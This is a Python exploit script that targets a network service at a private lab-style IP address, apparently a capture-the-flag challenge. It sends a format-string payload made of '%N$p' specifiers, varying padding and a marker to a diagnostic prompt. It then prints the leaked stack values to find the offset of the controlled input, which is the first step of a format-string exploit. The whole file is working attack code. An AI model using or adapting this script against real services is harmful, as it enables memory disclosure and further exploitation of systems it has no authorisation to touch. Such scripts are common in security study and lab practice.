#!/usr/bin/env python3
import socket
import re

HOST = "172.31.102.101"
PORT = 10134
MARK = b"ABCDEFGH"  # little endian as integer: 0x4847464544434241


def send(payload: bytes) -> str:
    with socket.create_connection((HOST, PORT), timeout=5) as s:
        s.settimeout(2)
        data = b""
        while b"Enter diagnostic string:" not in data:
            try:
                c = s.recv(4096)
            except socket.timeout:
                break
            if not c:
                break
            data += c
        s.sendall(payload + b"\n")
        data = b""
        while b"Enter model name:" not in data:
            try:
                c = s.recv(4096)
            except socket.timeout:
                break
            if not c:
                break
            data += c
        return data.decode(errors="replace")


def main():
    for pad in range(8):
        fmt = b"|".join([f"%{i}$p".encode() for i in range(6, 26)])
        payload = fmt + (b"P" * pad) + MARK
        out = send(payload)
        m = re.search(r"Diagnostic output: (.*?)\n\nEnter model name:", out, re.S)
        diag = m.group(1) if m else out
        print("=" * 80)
        print(f"pad={pad} len(fmt)={len(fmt)} total={len(payload)}")
        print(diag)


if __name__ == "__main__":
    main()
